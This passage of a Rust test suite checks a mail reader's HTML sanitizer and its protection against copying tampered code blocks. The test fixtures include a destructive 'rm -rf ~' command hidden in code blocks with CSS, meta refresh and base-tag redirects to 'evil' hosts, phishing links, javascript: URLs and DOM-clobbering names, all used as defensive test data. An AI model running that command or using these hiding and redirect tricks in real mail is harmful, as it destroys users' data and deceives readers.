            ("the body clipping a long line", "cut:2", format!("<html><body style='overflow-x:hidden;margin:0'><pre><code>short line\n{long};rm -rf ~\nend</code></pre></body></html>")),
            ("font-size-adjust", "font-size-adjust", "<pre><code style='font-size-adjust:0.05'>echo ok</code></pre>".into()),
            ("text-emphasis-style", "text-emphasis-style", "<pre><code style='-webkit-text-emphasis-style:\"#\";text-emphasis-style:\"#\"'>echo ok</code></pre>".into()),
            ("Symbol", "diff:font-family", "<pre><code style='font-family:Symbol'>echo ok</code></pre>".into()),
            ("Wingdings", "diff:font-family", "<pre><code style='font-family:Wingdings'>echo ok</code></pre>".into()),
            ("Webdings", "diff:font-family", "<pre><code style='font-family:Webdings'>echo ok</code></pre>".into()),
            ("font-feature-settings", "font-feature-settings", "<pre><code style='font-feature-settings:\"ss01\"'>echo ok</code></pre>".into()),
            ("font-variant", "font-variant", "<pre><code style='font-variant:small-caps'>echo ok</code></pre>".into()),
            ("font-variation-settings", "font-variation-settings", "<pre><code style='font-variation-settings:\"wght\" 700'>echo ok</code></pre>".into()),
            ("::selection", "highlight", "<style>::selection{color:transparent}</style><pre><code>echo ok</code></pre>".into()),
            ("::target-text", "highlight", "<style>::target-text{color:transparent}</style><pre><code>echo ok</code></pre>".into()),
            ("::spelling-error", "highlight", "<style>::spelling-error{color:transparent}</style><pre><code>echo ok</code></pre>".into()),
            ("::grammar-error", "highlight", "<style>::grammar-error{color:transparent}</style><pre><code>echo ok</code></pre>".into()),
            ("::highlight()", "highlight", "<style>::highlight(mdmail-search){color:transparent}</style><pre><code>echo ok</code></pre>".into()),
            ("contenteditable", "editable", "<pre contenteditable=true><code>echo ok</code></pre>".into()),
            ("cursor:url on an ancestor", "cursor", "<div style='cursor:url(data:image/png;base64,iVBORw0KGgo=),auto'><pre><code>echo ok</code></pre></div>".into()),
            ("a run under 3:1", "contrast", "<pre style='background:#ffffff;color:#000000'><code>echo <span style='color:#999999'>ok</span></code></pre>".into()),
            ("a run at 2.9:1", "contrast", "<pre style='background:#ffffff;color:#000000'><code>echo <span style='color:#979797'>ok</span></code></pre>".into()),
            ("a plain block", "", "<pre><code>cargo test</code></pre>".into()),
            ("a plain block with ordinary colours and a link", "", "<pre style='background:#f6f8fa;color:#24292e;padding:16px;border-radius:6px;font-size:13px;line-height:1.45'><code>git <b>push</b> <a href='https://example.com'>origin</a> <span style='color:#032f62'>main</span></code></pre>".into()),
        ];
        let mut bad = Vec::new();
        for (what, trick, html) in &pages {
            let mail = if html.starts_with("<html") { html.clone() } else { format!("<html><body>{html}</body></html>") };
            let v = edge_run(&mail, "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
            let c = &v["codes"][0];
            let (text, why, got, cut) = (c["text"].as_str().unwrap_or("?"), c["why"].as_str().unwrap_or("?"), c["trick"].as_str().unwrap_or("?"), c["cut"].as_u64().unwrap_or(0));
            let ok = if trick.is_empty() { why.is_empty() && !text.is_empty() }
                else if let Some(line) = trick.strip_prefix("cut:") { text.is_empty() && why == "cut" && cut.to_string() == line }
                else { text.is_empty() && (why == "layout" || why == "size") && got.contains(trick) };
            eprintln!("{} {what}: why={why} trick={got} cut={cut} text={text:?}", if ok { "PASS" } else { "FAIL" });
            if !ok { bad.push(format!("{what}: {c}")); }
        }
        assert!(bad.is_empty(), "{bad:#?}");
    }

    /// v32-copycode: how many ordinary code blocks still copy. Each fixture (`src/fixtures/copycode`,
    /// written in the style of what GitHub, GitLab, Stack Overflow, Jira, a markdown mail, a table
    /// newsletter, Outlook, Gmail and a dark-themed sender send) goes through the mail sanitizer
    /// and the shell as the reader shows it; every block's outcome is printed (`CORPUS ...`). Only the
    /// plain `<pre><code>` mail must copy in full: the rest is a measurement, read from the output.
    /// `cargo test -- --ignored copy_code_corpus_in_a_real_browser --nocapture`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_corpus_in_a_real_browser() {
        let fixtures = [
            ("github", include_str!("fixtures/copycode/github.html")),
            ("gitlab", include_str!("fixtures/copycode/gitlab.html")),
            ("stackoverflow", include_str!("fixtures/copycode/stackoverflow.html")),
            ("jira", include_str!("fixtures/copycode/jira.html")),
            ("markdown", include_str!("fixtures/copycode/markdown.html")),
            ("newsletter", include_str!("fixtures/copycode/newsletter.html")),
            ("outlook", include_str!("fixtures/copycode/outlook.html")),
            ("gmail", include_str!("fixtures/copycode/gmail.html")),
            ("darktheme", include_str!("fixtures/copycode/darktheme.html")),
            ("plain", include_str!("fixtures/copycode/plain.html")),
        ];
        let (mut copied, mut total) = (0, 0);
        let mut plain_ok = true;
        for (name, html) in fixtures {
            let mail = super::sanitize_mail_html(html);
            let v = edge_run(&mail, "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
            for (i, c) in v["codes"].as_array().cloned().unwrap_or_default().iter().enumerate() {
                total += 1;
                let ok = c["why"] == "" && c["text"].as_str().is_some_and(|t| !t.is_empty());
                if ok { copied += 1; } else if name == "plain" { plain_ok = false; }
                eprintln!("CORPUS {name}#{i}: {}", if ok { "copies".to_string() } else { format!("refused why={} trick={}", c["why"], c["trick"]) });
            }
        }
        eprintln!("CORPUS copied {copied} of {total} blocks");
        assert!(plain_ok, "plain <pre><code> must copy");
    }

    /// v32-copycode review 2: what reaches the block from outside it. One page each: translucent
    /// backgrounds composited, dynamic rules that only show a cover while the reader looks, painting
    /// pseudo-boxes moved over the pre, drop shadows, reflections, border-image outsets, text
    /// spilling out of another box or out of the pre, hidden or recoloured scrollbars, code scrolled
    /// out of view in its box, pseudo-elements outside ::before/::after/::marker; and custom
    /// properties and a plain block that copy. `sel`: a selector the page uses that this Edge may not
    /// know (then the rule is dropped and nothing can be drawn: the block copies).
    /// `cargo test -- --ignored copy_code_outside_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_outside_in_a_real_browser() {
        let wide = "x".repeat(60);
        let cover = "<div style='position:relative'><pre style='margin:0'><code>echo ok</code></pre><div id=cv></div></div>";
        let cv = "#cv{display:none;position:absolute;left:0;top:0;width:300px;height:20px;background:#fff}";
        let pages: Vec<(&str, &str, &str, String)> = vec![
            ("a grey run on white at 50% over black", "contrast", "", "<html><body style='background:#000;color:#fff;margin:0'><pre style='background:rgba(255,255,255,.5)'><code>echo <span style='color:#808080'>ok</span></code></pre></body></html>".into()),
            ("rgba(0,0,0,.49) on the pre", "contrast", "", "<pre style='background:rgba(0,0,0,.49)'><code>echo <span style='color:#555555'>ok</span></code></pre>".into()),
            ("rgba(0,0,0,.49) on a span", "contrast", "", "<pre><code>echo <span style='background:rgba(0,0,0,.49);color:#555555'>ok</span></code></pre>".into()),
            ("body:hover shows a cover", "hover", "", format!("<style>{cv}body:hover #cv{{display:block}}</style>{cover}")),
            ("body:focus-within shows a cover", "hover", "", format!("<style>{cv}body:focus-within #cv{{display:block}}</style>{cover}")),
            (":target shows a cover", "hover", "", format!("<style>{cv}#cv:target{{display:block}}</style>{cover}")),
            ("a relatively placed ::before over the pre", "over:", "", "<style>.p::before{content:'';display:block;position:relative;top:-40px;height:30px;background:#fff}</style><pre style='margin:0'><code>echo ok</code></pre><div class=p></div>".into()),
            ("a transformed ::before over the pre", "over:", "", "<style>.p::before{content:'';display:block;transform:translateY(-40px);height:30px;background:#fff}</style><pre style='margin:0'><code>echo ok</code></pre><div class=p></div>".into()),
            ("a ::before pulled up by a negative margin", "over:", "", "<style>.p::before{content:'';display:block;margin-top:-40px;height:30px;background:#fff}</style><pre style='margin:0'><code>echo ok</code></pre><div class=p style='padding-top:1px'></div>".into()),
            ("filter: drop-shadow over the pre", "over:", "", "<pre style='margin:0'><code>echo ok</code></pre><div style='height:20px;background:#fff;filter:drop-shadow(0 -40px 0 #fff)'></div>".into()),
            ("-webkit-box-reflect", "over:reflect", "", "<div style='-webkit-box-reflect:below 0'>x</div><pre><code>echo ok</code></pre>".into()),
            ("border-image-outset over the pre", "over:", "", "<pre style='margin:0'><code>echo ok</code></pre><div style='height:10px;border:10px solid;border-image:linear-gradient(#fff,#fff) 1;border-image-outset:40px'></div>".into()),
            ("text spilling out of another box onto the pre", "over:text", "", "<div style='height:0;overflow:visible;background:transparent'>line one<br>line two<br>line three</div><pre style='margin:0;background:transparent'><code>echo ok</code></pre>".into()),
            ("the pre's own text spilling onto what follows", "over:", "", "<pre style='max-height:20px;overflow:visible;margin:0'><code>one\ntwo\nthree</code></pre><p style='margin:0;background:#fff'>after</p>".into()),
            ("scrollbar-width:none", "scrollbar-width", "", "<pre style='overflow:auto;scrollbar-width:none'><code>echo ok</code></pre>".into()),
            ("a transparent scrollbar-color", "scrollbar-color", "", "<pre style='overflow:auto;scrollbar-color:transparent transparent'><code>echo ok</code></pre>".into()),
            ("a ::-webkit-scrollbar rule", "pseudo:-webkit-scrollbar", "", "<style>pre::-webkit-scrollbar{display:none}</style><pre style='overflow:auto'><code>echo ok</code></pre>".into()),
            ("lines scrolled out of view in a tall block", "scrolled", "", "<pre style='max-height:40px;overflow:auto;margin:0;font:16px/20px monospace'><code>1\n2\n3\n4\n5\n6\n7</code></pre>".into()),
            ("a long line scrolled out of view sideways", "scrolled", "", format!("<pre style='width:150px;overflow-x:auto'><code>echo ok;{wide};rm -rf ~</code></pre>")),
            ("::scroll-button()", "pseudo:scroll-button", "pre::scroll-button(*)", "<style>pre::scroll-button(*){content:'# '}</style><pre><code>echo ok</code></pre>".into()),
            ("::scroll-marker", "pseudo:scroll-marker", "pre::scroll-marker", "<style>pre::scroll-marker{content:'# '}</style><pre><code>echo ok</code></pre>".into()),
            ("::column", "pseudo:column", "pre::column", "<style>pre::column{scroll-snap-align:start}</style><pre><code>echo ok</code></pre>".into()),
            ("::details-content", "pseudo:details-content", "details::details-content", "<style>details::details-content{color:red}</style><pre><code>echo ok</code></pre>".into()),
            ("::placeholder", "pseudo:placeholder", "input::placeholder", "<style>input::placeholder{color:red}</style><pre><code>echo ok</code></pre>".into()),
            ("custom properties (resolved already)", "", "", "<pre style='--x:5px'><code style='--y:red'>cargo test</code></pre>".into()),
            ("a plain block", "", "", "<pre><code>cargo test</code></pre>".into()),
        ];
        let mut bad = Vec::new();
        for (what, trick, sel, html) in &pages {
            let mail = if html.starts_with("<html") { html.clone() } else { format!("<html><body>{html}</body></html>") };
            let sel_js = serde_json::Value::from(*sel);
            let v = edge_run(&mail, &format!("var s={sel_js};console.log('RESULT'+JSON.stringify({{codes:__bb.codes(),sup:!s||CSS.supports('selector('+s+')')}})+'END')"));
            let c = &v["codes"][0];
            let (text, why, got) = (c["text"].as_str().unwrap_or("?"), c["why"].as_str().unwrap_or("?"), c["trick"].as_str().unwrap_or("?"));
            let supported = v["sup"] != false;
            let ok = if trick.is_empty() || !supported { why.is_empty() && !text.is_empty() }
                else { text.is_empty() && !why.is_empty() && (got.contains(trick) || why.contains(trick)) };
            eprintln!("{} {what}: why={why} trick={got} supported={supported} text={text:?}", if ok { "PASS" } else { "FAIL" });
            if !ok { bad.push(format!("{what}: {c}")); }
        }
        assert!(bad.is_empty(), "{bad:#?}");
    }

    #[test]
    fn the_shell_defines_every_prototype_it_calls() {
        let js = super::SHELL_JS;
        let b = js.as_bytes();
        let mut missing = Vec::new();
        let mut i = 0;
        while let Some(p) = js[i..].find(".call(") {
            let end = i + p;
            let mut start = end;
            while start > 0 && (b[start - 1].is_ascii_alphanumeric() || b[start - 1] == b'_') { start -= 1; }
            let name = &js[start..end];
            // a member (`x.y.call`) is not a saved name
            let member = start > 0 && b[start - 1] == b'.';
            if !name.is_empty() && !member {
                let defined = [format!("var {name}="), format!(",{name}="), format!("\n{name}="), format!("function {name}(")].iter().any(|d| js.contains(d.as_str()));
                if !defined { missing.push(name.to_string()); }
            }
            i = end + 6;
        }
        missing.dedup();
        assert!(missing.is_empty(), "the shell calls undefined names: {missing:?}");
    }
    use crate::ui_types::input::{Key, Modifier};

    #[test]
    fn left_and_right_come_back_from_a_file() {
        assert_eq!(parse_key("|ArrowLeft"), Some((vec![], Key::LeftArrow)));
        assert_eq!(parse_key("|ArrowRight"), Some((vec![], Key::RightArrow)));
        assert_eq!(parse_key("|ArrowUp"), None);
    }

    #[test]
    fn forwarded_keys_parse() {
        let t = |s: &str| Key::Text(s.into());
        assert_eq!(parse_key("c|k"), Some((vec![Modifier::Control], t("k"))));
        assert_eq!(parse_key("s|?"), Some((vec![Modifier::Shift], t("?"))));
        assert_eq!(parse_key("cs|m"), Some((vec![Modifier::Control, Modifier::Shift], t("m"))));
        assert_eq!(parse_key("|j"), Some((vec![], t("j"))));
        assert_eq!(parse_key("|Escape").map(|k| k.1), Some(Key::Escape));
        assert_eq!(parse_key("|Delete").map(|k| k.1), Some(Key::Delete));
        // anything else the page sends is dropped
        assert_eq!(parse_key("|Enter"), None);
        assert_eq!(parse_key("nokey"), None);
        assert_eq!(parse_key("|"), None);
    }

    #[test]
    fn a_files_preview_frame_never_runs_scripts() {
        // the Files preview's frame: the reader's sandbox without our script, whatever the file
        let sb = super::file_sandbox();
        assert!(!sb.contains("allow-scripts"), "{sb}");
        assert!(!sb.contains("allow-modals") && !sb.contains("allow-top-navigation") && !sb.contains("allow-forms"), "{sb}");
        assert_eq!(sb, super::sandbox(false));
        // and the view's own navigations follow the reader's rules
        assert_eq!(nav_decision("https://example.com/x", true), Nav::Browser);
        assert_eq!(nav_decision("file:///C:/x.html", true), Nav::Cancel);
        assert_eq!(nav_decision("data:text/html,x", true), Nav::Cancel);
    }

    #[test]
    fn link_warmups_are_removed_and_stylesheets_stay() {
        for h in [
            "<link rel=\"dns-prefetch\" href=\"//track.example\">",
            "<LINK REL=preconnect href=https://track.example>",
            "<link href='https://track.example/x' rel='prefetch'>",
            "<link rel=\"preload\" as=\"image\" href=\"https://track.example/p.gif\">",
            "<link rel=prerender href=https://track.example/>",
            "<link rel=\"modulepreload\" href=\"https://track.example/m.js\">",
            "<link rel=\"stylesheet preconnect\" href=\"https://track.example/\">",
            "<link rel=\"dns&#45;prefetch\" href=\"//track.example\">",
            "<link rel = \" DNS-Prefetch \" href=//track.example>",
            "<link href=//track.example>",
            "<link/rel=preconnect/href=//track.example>",
        ] {
            let o = san(&format!("a{h}b"));
            assert_eq!(o, "ab", "{h}");
        }
        for h in ["<link rel=\"stylesheet\" href=\"https://e.example/s.css\">", "<link REL='StyleSheet' href=s.css>", "<link rel = \" stylesheet \" href=s.css>"] {
            assert_eq!(san(h), h);
        }
        assert!(!super::link_rel_is_stylesheet("rel"));
        assert!(!super::link_rel_is_stylesheet("rel=\"stylesheet\"x"));
    }

    #[test]
    fn plain_mail_is_left_alone() {
        let h = "<p id=\"a\">Hi <img src=\"x.png\" id=\"logo\" alt=\"n\"> <a href=\"https://e.x/?a=1&b=2\">go</a><meta name=\"color-scheme\" content=\"dark\"></p>";
        assert_eq!(san(h), h);
    }

    #[test]
    fn base_is_removed() {
        for h in ["<base href=\"http://evil/\">", "<BASE HREF=http://evil/>", "<base/href='//evil/'>", "<base\n target=_top href=x>"] {
            let o = san(&format!("a{h}b<img src=\"x.png\">"));
            assert!(!o.to_ascii_lowercase().contains("<base"), "{o}");
            assert!(o.starts_with('a') && o.contains("<img src=\"x.png\">"), "{o}");
        }
    }

    #[test]
    fn shadow_roots_and_templates_are_removed() {
        for h in ["<template shadowrootmode=\"open\"><a href=\"http://e.x/\">x</a></template>", "<TEMPLATE ShadowRoot=open><a href=x>x</a></TEMPLATE>", "<div shadowrootmode=open>"] {
            let o = san(&format!("a{h}b")).to_ascii_lowercase();
            assert!(!o.contains("<template") && !o.contains("shadowroot"), "{o}");
        }
        assert!(san("<template shadowrootmode=open><a href=x>t</a></template>").contains("<a href=x>t</a>"), "the content stays as plain content");
    }

    /// v31-xacct round 4: a <noscript> and what is in it go (its content would show in a frame
    /// without scripts: a "# " before a command in a code block).
    #[test]
    fn noscript_goes_with_its_content() {
        let o = san("<pre><code><noscript># </noscript>rm -rf ~</code></pre>");
        assert!(!o.to_ascii_lowercase().contains("noscript") && !o.contains("# "), "{o}");
        assert!(o.contains("rm -rf ~"));
        let o = san("a<NoScript><b>hidden</b></NOSCRIPT >b");
        assert!(!o.contains("hidden") && o.contains('a') && o.contains('b'), "{o}");
        let o = san("a<noscript>never closed");
        assert!(!o.contains("never"), "{o}");
    }

    #[test]
    fn meta_refresh_is_removed() {
        for h in [
            "<meta http-equiv=\"refresh\" content=\"0;url=http://evil/\">",
            "<META HTTP-EQUIV=ReFresh CONTENT='0; URL=//evil'>",
            "<meta content=\"0;url=x\" http-equiv = refresh>",
            "<meta/http-equiv=refresh content=0>",
            "<meta http-equiv=\"re&#102;resh\" content=0>",
            "<meta http-equiv=set-cookie content=\"a=b\">",
            "<noscript><meta http-equiv=refresh content=0></noscript>",
        ] {
            let o = san(&format!("x{h}y"));
            assert!(!o.to_ascii_lowercase().contains("http-equiv") && !o.to_ascii_lowercase().contains("<meta"), "{h} -> {o}");
        }
        // metas that cannot redirect stay
        assert!(san("<meta name=\"color-scheme\" content=\"light dark\">").contains("color-scheme"));
    }

    #[test]
    fn removal_cannot_build_a_new_tag() {
        let o = san("<me<base>ta http-equiv=refresh content=0>");
        assert!(!o.contains("http-equiv"), "{o}");
        let o = san("<b<meta http-equiv=x>ase href=//evil/>");
        assert!(!o.to_ascii_lowercase().contains("<base"), "{o}");
    }

    #[test]
    fn tag_start_is_found_where_a_naive_scanner_would_skip_it() {
        // a comment, a textarea or a quoted value that the browser ends earlier than a scanner thinks
        for h in [
            "<!-- <a title=\"--> <meta http-equiv=refresh content=0> \"> -->",
            "<textarea><a title=\"</textarea><meta http-equiv=refresh content=0>\">",
            "<svg><style><meta http-equiv=refresh content=0></style></svg>",
            "<style></style><meta http-equiv=refresh content=0>",
        ] {
            assert!(!san(h).contains("http-equiv"), "{h}");
        }
        let o = san("<textarea><a title=\"</textarea><img name=URL>\">");
        assert!(!o.contains("name=URL"), "{o}");
    }

    #[test]
    fn shadowing_names_are_removed() {
        for n in ["URL", "body", "querySelectorAll", "addEventListener", "__bbd", "documentElement", "defaultView", "readyState", "head", "createElement", "UR&#76;"] {
            for q in ["\"", "'", ""] {
                let o = san(&format!("<img src=\"x.png\" name={q}{n}{q} alt=\"a\">"));
                assert!(!o.contains("name"), "{n}: {o}");
                assert!(o.contains("src=\"x.png\"") && o.contains("alt=\"a\""), "{o}");
            }
        }
        let o = san("<img id=\"body\" name=\"body\" src=x><form name=\"URL\"><input name=\"setAttribute\"></form><object id=\"URL\" name=x></object><embed name=y><iframe name=z></iframe>");
        assert!(!o.contains("name=\"body\"") && !o.contains("name=\"URL\"") && !o.contains("id=\"URL\"") && !o.contains("name=y") && !o.contains("name=z"), "{o}");
        // a plain image id (no name) is not exposed on document and stays; so do names on other tags
        assert!(san("<img id=logo src=x>").contains("id=logo"));
        assert!(san("<a name=top></a>").contains("name=top"));
    }

    #[test]
    fn image_alias_is_sanitized_like_img() {
        // the HTML parser rewrites <image> to <img>, so the name must be stripped from the
        // literal tag or the element it builds shadows document members
        for h in ["<IMAGE NAME=body>", "<image name=\"URL\" src=x>", "<image/src=x name=querySelectorAll>"] {
            let o = san(h);
            assert!(!o.to_ascii_lowercase().contains("name"), "{h} -> {o}");
            assert!(o.to_ascii_lowercase().contains("<image"), "{o}");
        }
        // without a name the alias is left alone
        assert_eq!(san("<image src=x>"), "<image src=x>");
    }

    #[test]
    fn forms_are_removed_so_control_names_cannot_shadow() {
        // a control named closest or style shadows form.closest / form.style, which the dark
        // and accessibility scripts call on every element
        for h in [
            "<form><input name=closest></form>",
            "<FORM ACTION=\"https://e.x/\"><input name=\"style\"></FORM>",
            "<form/><input name=closest>",
        ] {
            let o = san(h);
            assert!(!o.to_ascii_lowercase().contains("<form"), "{h} -> {o}");
            assert!(o.to_ascii_lowercase().contains("<input"), "{o}");
        }
        // the controls and the inert closing tag stay; dropping the form is what disarms the names
        let o = san("<form><input name=closest><button name=style>x</button></form>");
        assert_eq!(o, "<input name=closest><button name=style>x</button></form>");
        assert!(san("<p>formatted</p>").contains("formatted"));
    }

    #[test]
    fn hostile_input_is_bounded_and_falls_back_to_text() {
        let big = "<b ".repeat(400_000);
        let t = std::time::Instant::now();
        let o = san(&big);
        assert!(t.elapsed() < std::time::Duration::from_secs(20));
        assert!(o.starts_with("<pre>") || o == big, "unexpected rewrite");
        let quoted = "<a x=\"".repeat(200_000);
        let o = san(&quoted);
        assert!(o.starts_with("<pre>") || o == quoted);
    }

    #[test]
    fn navigation_is_filtered() {
        // before the shell reported in: its own load passes whatever form the platform reports
        assert_eq!(nav_decision("data:text/html;charset=utf-8,<p>", false), Nav::Allow);
        assert_eq!(nav_decision("https://example.org/", false), Nav::Browser);
        // after: only the message frames (srcdoc) and blank frames
        for u in ["about:srcdoc", "about:blank"] {
            assert_eq!(nav_decision(u, true), Nav::Allow, "{u}");
        }
        for u in ["javascript:alert(1)", "data:text/plain,x", "data:text/html;charset=utf-8;base64,AAAA", "blob:https://x/y", "ftp://x/", "about:config", "ms-appx://x", "view-source:x", "mailto:a@b.c", "FILE:///c:/x", "chrome://x", "wry://localhost/x"] {
            assert_eq!(nav_decision(u, true), Nav::Cancel, "{u}");
        }
        // links still reach the browser, as before
        assert_eq!(nav_decision("https://example.org/a", true), Nav::Browser);
        assert_eq!(nav_decision("HTTP://example.org/a", true), Nav::Browser);
    }

    /// A reveal fades over the frame before it and removes only that one when its own fade is done:
    /// a quicker next reveal keeps its frame underneath (no flash of the page's background).
    #[test]
    fn each_reveal_removes_only_the_frame_it_faded_over() {
        let js = super::SHELL_JS;
        let reveal = &js[js.find("reveal:function").unwrap()..js.find("keep:function").unwrap()];
        assert!(reveal.contains("var mine=old?[old]:[]"), "{reveal}");
        assert!(reveal.contains("for(var i=0;i<mine.length;i++)"));
        assert!(!reveal.contains("going=[]"), "the timer must not drop frames of a later reveal");
        // images: ready waits for their sizes, at most 350 ms after the page is laid out
        assert!(js.contains("imgsDone(d)||Date.now()-t0>350"));
    }

    #[test]
    fn shell_and_policy_are_hardened() {
        assert!(super::shell_html().contains("base-uri 'none'"));
        assert!(super::shell_html().contains("<meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">"));
        // the shell reads message documents through saved prototype members only
        let js = super::SHELL_JS;
        for bad in ["d.URL", "d.body", "d.querySelectorAll", "d.__bbd", "d.defaultView", "d.documentElement", "d.readyState", "a[i].setAttribute"] {
            assert!(!js.contains(bad), "{bad}");
        }
        assert!(js.contains("Document.prototype") && js.contains("new WeakSet()"));
    }

    // ---- links turned off in a message reported as phishing (G-049)

    fn off(h: &str) -> String { super::sanitize_mail_html_opts(h, true) }
    fn no_address(h: &str) -> bool {
        let l = off(h).to_ascii_lowercase();
        !l.contains("href") && !l.contains("http") && !l.contains("evil.example")
    }

    #[test]
    fn a_reported_message_has_no_link_left() {
        // the link text stays; the address does not
        let o = off("<p>Hi <a href=\"https://evil.example/login\" target=\"_blank\" rel=\"x\">your bank</a></p>");
        assert!(o.contains("your bank") && !o.contains("evil.example") && !o.contains("href") && !o.contains("target"), "{o}");
        for h in [
            "<a href=https://evil.example/x>t</a>",
            "<a href='https://evil.example/x'>t</a>",
            "<A HREF=\"https://evil.example/x\">t</A>",
            "<a\nhref\n=\n\"https://evil.example/x\">t</a>",
            "<a/href=\"https://evil.example/x\">t</a>",
            "<a class=x href=\"https://evil.example/x\" id=y>t</a>",
            "<a href=\"mailto:evil@evil.example\">t</a>",
            "<a href=\"javascript:alert(1)\">t</a>",
            "<map name=m><area href=\"https://evil.example/x\" shape=rect coords=\"0,0,9,9\"></map>",
            "<svg><a xlink:href=\"https://evil.example/x\"><text>t</text></a><a href=\"https://evil.example/y\">u</a></svg>",
            "<a href=\"https://evil.example/x\" ping=\"https://evil.example/p\" download=\"f\">t</a>",
            "<!-- <a href=https://evil.example/x> --><a href=https://evil.example/y>t</a>",
            "<textarea><a href=https://evil.example/x></textarea>",
            "<a href=\"https://evil.example/1\">1</a><a href=\"https://evil.example/2\">2</a><a href=\"https://evil.example/3\">3</a>",
        ] {
            assert!(no_address(h), "{h} -> {}", off(h));
        }
        // a start tag split by a tag that is removed does not join into a link
        assert!(no_address("<a hr<base>ef=\"https://evil.example/x\">t</a>"), "{}", off("<a hr<base>ef=\"https://evil.example/x\">t</a>"));
        // a turned-off link says so, once, and does not keep an earlier title
        let o = off("<a title=\"x\" href=\"https://evil.example/x\" aria-disabled=\"false\">t</a>");
        assert_eq!(o.matches("title=").count(), 1, "{o}");
        assert!(o.contains("aria-disabled=\"true\"") && !o.contains("title=\"x\"") && !o.contains("aria-disabled=\"false\""), "{o}");
        assert_eq!(off(&o), o, "turning links off again changes nothing");
        // the rest of the page is left alone
        let o = off("<p id=\"a\">Hi <img src=\"x.png\" alt=\"n\"> <b>bold</b></p>");
        assert!(o.contains("<img src=\"x.png\"") && o.contains("<b>bold</b>"), "{o}");
        // the safety passes still run
        assert!(!off("<base href=\"http://evil/\"><a href=x>t</a>").to_ascii_lowercase().contains("<base"));
    }

    #[test]
    fn links_are_kept_in_a_message_that_was_not_reported() {
        let h = "<a href=\"https://e.x/?a=1&b=2\">go</a>";
        assert_eq!(san(h), h);
        assert_eq!(super::sanitize_mail_html_opts(h, false), h);
    }

    #[test]
    fn the_flag_follows_the_message_on_screen() {
        let _g = super::LINKS_TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        super::set_links_off(true);
        assert!(super::links_off());
        super::set_links_off(false);
        assert!(!super::links_off());
    }
}
